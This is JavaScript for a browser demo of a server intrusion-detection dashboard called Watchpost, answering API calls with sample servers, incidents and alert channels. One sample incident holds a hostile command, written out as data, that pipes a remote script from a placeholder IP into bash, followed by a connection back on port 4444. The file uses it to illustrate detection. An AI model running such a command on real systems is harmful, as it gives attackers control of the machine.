/* Watchpost interactive demo.
 * Answers the dashboard's /api/* calls in the browser with in-memory sample data.
 * Nothing is sent to a server; a refresh resets everything. */
(() => {
  "use strict";
  const now = () => Date.now() / 1000, H = 3600, M = 60, D = 86400;
  const FLAG = "watchpost-demo-auth";
  const DEMO_CMD_NOTE = "  # demo token: your real dashboard gives you a working one";

  // ------------------------------------------------------------------ sample state
  const servers = [
    { id: 1, name: "web-01", status: "online", mode: "active", learning_until: now() - 5 * H, last_seen: now(), maintenance_until: 0, os: "Ubuntu 24.04", agent_version: "0.1.0",
      inventory: { services: [{ name: "nginx", ports: [80, 443] }, { name: "php-fpm", ports: [] }, { name: "sshd", ports: [22] }], watched_count: 41 } },
    { id: 2, name: "db-01", status: "online", mode: "active", learning_until: now() - 9 * H, last_seen: now(), maintenance_until: 0, os: "Debian 12", agent_version: "0.1.0",
      inventory: { services: [{ name: "postgres", ports: [5432] }, { name: "sshd", ports: [22] }], watched_count: 33 } },
    { id: 3, name: "staging", status: "online", mode: "learning", learning_until: now() + 14 * H, last_seen: now(), maintenance_until: 0, os: "Ubuntu 22.04", agent_version: "0.1.0",
      inventory: { services: [{ name: "node", ports: [3000] }], watched_count: 28 } },
  ];
  const labels = { block_ip: "Block this IP", kill_process: "Stop the process", whitelist: "This is normal, trust it", resolve: "Mark resolved" };
  const incidents = [
    { id: 11, server_id: 1, server_name: "web-01", severity: "critical", status: "open", title: "nginx started a shell and fetched a script", first_seen: now() - 22 * M, last_seen: now() - 4 * M, attacker_ip: "203.0.113.42",
      what: "The nginx web server process started /bin/sh, which ran curl to download a script from 203.0.113.42 and piped it into bash.",
      why: "Web servers do not normally launch shells. This pattern is how a web app flaw is turned into full control of the machine.",
      available: ["block_ip", "kill_process", "whitelist", "resolve"], actions: [],
      events: [
        { ts: now() - 22 * M, kind: "exec", severity: "critical", data: { command: "sh -c curl -s http://203.0.113.42/x.sh | bash" } },
        { ts: now() - 21 * M, kind: "outbound", severity: "high", data: { process: "curl", remote_ip: "203.0.113.42", remote_port: 80 } },
        { ts: now() - 20 * M, kind: "file_change", severity: "high", data: { path: "/etc/cron.d/update", change: "created" } },
        { ts: now() - 4 * M, kind: "outbound", severity: "medium", data: { process: "bash", remote_ip: "203.0.113.42", remote_port: 4444 } }] },
    { id: 12, server_id: 1, server_name: "web-01", severity: "high", status: "open", title: "Successful login after a password-guessing run", first_seen: now() - 3 * H, last_seen: now() - 3 * H, attacker_ip: "198.51.100.7",
      what: "root logged in over SSH from 198.51.100.7 right after 37 failed attempts from the same address.",
      why: "A login that succeeds straight after many failures usually means the password was guessed.",
      available: ["block_ip", "whitelist", "resolve"], actions: [],
      events: [{ ts: now() - 3 * H, kind: "login", severity: "high", data: { user: "root", ip: "198.51.100.7", failures: 37 } }] },
    { id: 9, server_id: 2, server_name: "db-01", severity: "medium", status: "mitigated", title: "authorized_keys changed", first_seen: now() - 2 * D, last_seen: now() - 2 * D, attacker_ip: "",
      what: "A new SSH key was added to /root/.ssh/authorized_keys.", why: "A new key gives lasting access even if the password changes.",
      available: ["resolve"], actions: [{ line: "Key removed by you, 2 days ago" }],
      events: [{ ts: now() - 2 * D, kind: "file_change", severity: "medium", data: { path: "/root/.ssh/authorized_keys", change: "modified" } }] },
    { id: 7, server_id: 3, server_name: "staging", severity: "low", status: "resolved", title: "Unusual admin login hour", first_seen: now() - 5 * D, last_seen: now() - 5 * D, attacker_ip: "",
      what: "An admin signed in at 03:12, outside the usual pattern.", why: "One weak signal on its own. Logged for your records.",
      available: [], actions: [], events: [{ ts: now() - 5 * D, kind: "login", severity: "low", data: { user: "deploy", ip: "192.0.2.15" } }] },
  ];
  const baselines = {
    1: [{ id: 1, kind: "exec", label: "nginx runs logrotate", source: "learned", hits: 41, last_seen: now() - 2 * H },
        { id: 2, kind: "outbound", label: "php-fpm connects to api.stripe.com", source: "learned", hits: 212, last_seen: now() - 5 * M },
        { id: 3, kind: "login", label: "Admin logins from Bangladesh, 09:00 to 23:00", source: "learned", hits: 18, last_seen: now() - 9 * H }],
    2: [{ id: 4, kind: "exec", label: "postgres runs pg_archivecleanup", source: "learned", hits: 96, last_seen: now() - 1 * H },
        { id: 5, kind: "fileread", label: "backup user reads .pgpass", source: "whitelist", hits: 7, last_seen: now() - 6 * H }],
    3: [],
  };
  const channels = [{ id: 1, type: "telegram", name: "On-call phone", config: { bot_token: "…x9Qa", chat_id: "…4821" } }];
  const types = {
    telegram: { required: ["bot_token", "chat_id"], optional: ["allowed_user_ids"] },
    slack: { required: ["webhook_url"], optional: ["signing_secret"] },
    discord: { required: ["webhook_url"], optional: [] },
    email: { required: ["to"], optional: [] },
    webhook: { required: ["url"], optional: ["secret"] },
  };
  const prefs = { min_severity: "medium", quiet_enabled: "1", quiet_start: "23:00", quiet_end: "07:00", timezone: "Asia/Dhaka" };
  let nextId = 100;

  const eventCount = (i) => i.events.length;
  const view = (i) => ({ ...i, event_count: eventCount(i) });
  const withCounts = (s) => ({ ...s, open_incidents: incidents.filter((i) => i.server_id === s.id && i.status === "open").length });

  const json = (data, status = 200) => new Response(JSON.stringify(data), { status, headers: { "Content-Type": "application/json" } });
  const readOnly = (msg) => json({ detail: msg }, 400);
  const mask = (v) => (v ? "…" + String(v).slice(-4) : v);

  // ------------------------------------------------------------------ fake alert preview
  function showAlertPreview(ch) {
    const open = incidents.find((i) => i.status === "open") || incidents[0];
    const box = document.createElement("div");
    box.setAttribute("role", "dialog");
    Object.assign(box.style, { position: "fixed", inset: "0", background: "rgba(0,0,0,.55)", zIndex: 100, display: "flex", alignItems: "center", justifyContent: "center", padding: "16px" });
    const card = document.createElement("div");
    Object.assign(card.style, { background: "#fff", color: "#111", borderRadius: "14px", padding: "18px 20px", maxWidth: "400px", font: "15px/1.5 system-ui,sans-serif", boxShadow: "0 10px 40px rgba(0,0,0,.4)" });
    const btns = ["Block IP", "Kill process", "Trust"].map((b) => `<span style="border:1px solid #0b6e66;color:#0b6e66;border-radius:7px;padding:4px 10px;font-size:13px">${b}</span>`).join(" ");
    card.innerHTML = `<div style="font-size:12px;color:#666;margin-bottom:6px">Sample alert preview · ${ch ? ch.type : "channel"} · "${(ch && ch.name) || "channel"}"</div>
      <div><b style="color:#c0262d">${open.severity.toUpperCase()}</b> · ${open.server_name}</div>
      <div style="margin:6px 0">${open.title}.</div>
      <div style="color:#555;font-size:13px">Source ${open.attacker_ip || "n/a"}</div>
      <div style="display:flex;gap:6px;flex-wrap:wrap;margin-top:10px">${btns}</div>
      <div style="font-size:12px;color:#666;margin-top:12px">In the real app this message is delivered to your chat. Nothing was sent from this demo.</div>
      <button style="margin-top:12px;padding:7px 14px;border:0;border-radius:8px;background:#0b6e66;color:#fff;cursor:pointer">Close</button>`;
    card.querySelector("button").onclick = () => box.remove();
    box.onclick = (e) => { if (e.target === box) box.remove(); };
    box.append(card); document.body.append(box);
  }

  // ------------------------------------------------------------------ mock API
  const realFetch = window.fetch.bind(window);
  window.fetch = async (input, init = {}) => {
    const url = new URL(typeof input === "string" ? input : input.url, location.origin);
    const p = url.pathname, method = (init.method || "GET").toUpperCase();
    if (!p.startsWith("/api/")) return realFetch(input, init);
    let body = {}; try { body = init.body ? JSON.parse(init.body) : {}; } catch { /* ignore */ }
    let m;

    // auth
    if (p === "/api/auth/me") return sessionStorage.getItem(FLAG) ? json({ public_url: location.origin }) : json({ detail: "Not signed in" }, 401);
    if (p === "/api/auth/login") { sessionStorage.setItem(FLAG, "1"); return json({ ok: true }); }
    if (p === "/api/auth/logout") { sessionStorage.removeItem(FLAG); return json({ ok: true }); }
    if (!sessionStorage.getItem(FLAG)) return json({ detail: "Not signed in" }, 401);

    if (method === "GET") {
      if (p === "/api/servers") return json(servers.map(withCounts));
      if (p === "/api/incidents") {
        const q = url.searchParams, st = q.get("status"), sv = q.get("severity"), sid = q.get("server_id"), s = (q.get("q") || "").toLowerCase();
        const items = incidents.filter((i) => (!st || i.status === st) && (!sv || i.severity === sv) && (!sid || String(i.server_id) === sid) && (!s || (i.title + i.what + i.attacker_ip).toLowerCase().includes(s))).map(view);
        return json({ total: items.length, items });
      }
      if ((m = p.match(/^\/api\/incidents\/(\d+)$/))) {
        const i = incidents.find((x) => x.id === +m[1]); if (!i) return json({ detail: "Not found" }, 404);
        return json({ incident: view(i), events: i.events, actions: i.actions, available: i.available, labels });
      }
      if ((m = p.match(/^\/api\/servers\/(\d+)\/baselines$/))) return json(baselines[m[1]] || []);
      if (p === "/api/channels") return json(channels);
      if (p === "/api/channel-types") return json(types);
      if (p === "/api/preferences") return json(prefs);
      return json({ detail: "Not found" }, 404);
    }

    // servers
    if ((m = p.match(/^\/api\/servers\/(\d+)\/maintenance$/)) && method === "POST") {
      const s = servers.find((x) => x.id === +m[1]); if (s) s.maintenance_until = body.minutes ? now() + body.minutes * M : 0; return json({ ok: true });
    }
    if ((m = p.match(/^\/api\/servers\/(\d+)\/mode$/)) && method === "POST") {
      const s = servers.find((x) => x.id === +m[1]);
      if (s) { s.mode = body.mode; s.learning_until = body.mode === "learning" ? now() + 24 * H : now() - 1; } return json({ ok: true });
    }
    if ((m = p.match(/^\/api\/servers\/(\d+)$/)) && method === "DELETE") {
      const id = +m[1], k = servers.findIndex((x) => x.id === id);
      if (k >= 0) servers.splice(k, 1);
      for (let n = incidents.length - 1; n >= 0; n--) if (incidents[n].server_id === id) incidents.splice(n, 1);
      return json({ ok: true });
    }
    if (p === "/api/enrollment" && method === "POST") {
      const tok = "wpe_demo" + Math.random().toString(36).slice(2, 10);
      return json({ command: `curl -fsSL ${location.origin}/install.sh | sudo bash -s -- --token ${tok}${DEMO_CMD_NOTE}`, secure: true });
    }

    // incidents
    if ((m = p.match(/^\/api\/incidents\/(\d+)\/actions$/)) && method === "POST") {
      const i = incidents.find((x) => x.id === +m[1]); if (!i) return json({ detail: "Not found" }, 404);
      const a = body.action, ip = i.attacker_ip || "the address";
      const msg = { block_ip: `Blocked ${ip} on ${i.server_name}`, kill_process: `Stopped the process on ${i.server_name}`, whitelist: "Trusted. Same behavior will not alert again", resolve: "Marked resolved" }[a];
      if (!msg) return json({ detail: "Unknown action" }, 400);
      i.actions.push({ line: `${msg} (demo)` });
      if (a === "block_ip" || a === "kill_process") { i.status = "mitigated"; i.available = ["resolve"]; }
      else if (a === "whitelist") { i.status = "whitelisted"; i.available = []; (baselines[i.server_id] = baselines[i.server_id] || []).push({ id: nextId++, kind: "exec", label: i.title, source: "whitelist", hits: 1, last_seen: now() }); }
      else { i.status = "resolved"; i.available = []; }
      return json({ message: msg });
    }

    // learned behavior
    if ((m = p.match(/^\/api\/baselines\/(\d+)$/)) && method === "DELETE") {
      for (const k of Object.keys(baselines)) baselines[k] = baselines[k].filter((b) => b.id !== +m[1]);
      return json({ ok: true });
    }

    // notifications
    if (p === "/api/channels" && method === "POST") {
      const spec = types[body.type]; if (!spec) return json({ detail: "Unknown channel type" }, 400);
      const config = {}; for (const [k, v] of Object.entries(body.config || {})) config[k] = /token|secret|url|chat_id|^to$/.test(k) ? mask(v) : v;
      channels.push({ id: nextId++, type: body.type, name: body.name || body.type[0].toUpperCase() + body.type.slice(1), config });
      return json({ ok: true });
    }
    if ((m = p.match(/^\/api\/channels\/(\d+)\/test$/)) && method === "POST") { showAlertPreview(channels.find((c) => c.id === +m[1])); return json({ ok: true }); }
    if ((m = p.match(/^\/api\/channels\/(\d+)$/)) && method === "DELETE") { const k = channels.findIndex((c) => c.id === +m[1]); if (k >= 0) channels.splice(k, 1); return json({ ok: true }); }
    if (p === "/api/preferences" && method === "PUT") { Object.assign(prefs, body); return json({ ok: true }); }

    return readOnly("Not available in the demo.");
  };

  // ------------------------------------------------------------------ demo chrome: login note + hints
  function addLoginNote() {
    const form = document.querySelector("form.login");
    if (!form || form.querySelector(".demo-note")) return;
    const pw = form.querySelector("input[type=password]");
    const note = document.createElement("div");
    note.className = "demo-note";
    Object.assign(note.style, { background: "#e8f5f3", border: "1px solid #b6dcd7", color: "#0b4f49", borderRadius: "10px", padding: "10px 12px", margin: "12px 0", font: "14px/1.45 system-ui,sans-serif" });
    note.innerHTML = "<b>Demo with sample data.</b> Type any password (try <code>demo</code>) or use the button below. Nothing is sent anywhere. Please don't enter real secrets.";
    const btn = document.createElement("button");
    btn.type = "button"; btn.className = "btn"; btn.textContent = "Continue with demo";
    btn.style.marginTop = "8px";
    btn.onclick = () => { pw.value = "demo"; form.requestSubmit(); };
    form.insertBefore(note, pw);
    form.append(btn);
    pw.value = "demo";
  }

  const HINTS = {
    "": "Try it: open “2 open incidents”, click an incident, then press Block this IP. You can also pause alerts or click Add a server.",
    "#/servers": "Try it: open “2 open incidents”, click an incident, then press Block this IP. You can also pause alerts or click Add a server.",
    "#/incidents": "Click an incident to read what happened and why it matters, then use the action buttons. Filter by status or severity above.",
    "#/baselines": "This is what Watchpost treats as normal for a server. Remove an entry and the same behavior would alert next time.",
    "#/settings": "Add a channel with made-up values, then press Send test to preview the alert you would get on your phone.",
  };
  let hintDismissed = false;
  function renderHint() {
    let bar = document.getElementById("demo-hint");
    const main = document.getElementById("main");
    if (!main || hintDismissed) { if (bar) bar.remove(); return; }
    const text = location.hash.startsWith("#incident-") ? "Use the buttons on the right to contain the incident. Nothing real happens in the demo." : (HINTS[location.hash] ?? HINTS[""]);
    if (!bar) {
      bar = document.createElement("div"); bar.id = "demo-hint";
      Object.assign(bar.style, { background: "#fff8e1", border: "1px solid #f0d78a", color: "#5c4400", borderRadius: "10px", padding: "9px 12px", margin: "0 0 14px", font: "14px/1.45 system-ui,sans-serif", display: "flex", gap: "10px", alignItems: "flex-start" });
      const t = document.createElement("span"); t.style.flex = "1"; bar.append(t);
      const x = document.createElement("button"); x.textContent = "×"; x.setAttribute("aria-label", "Dismiss hint");
      Object.assign(x.style, { border: 0, background: "transparent", fontSize: "18px", lineHeight: "1", cursor: "pointer", color: "#5c4400" });
      x.onclick = () => { hintDismissed = true; bar.remove(); };
      bar.append(x);
    }
    const full = "💡 " + text;
    if (bar.firstChild.textContent !== full) bar.firstChild.textContent = full;
    if (main.firstChild !== bar) main.prepend(bar);
  }

  function onDom() { addLoginNote(); renderHint(); }
  new MutationObserver(onDom).observe(document.documentElement, { childList: true, subtree: true });
  window.addEventListener("hashchange", onDom);
  document.addEventListener("DOMContentLoaded", onDom);

  document.addEventListener("click", (e) => {
    if (e.target.id === "demo-reset") { e.preventDefault(); sessionStorage.removeItem(FLAG); location.hash = ""; location.reload(); }
  });
})();
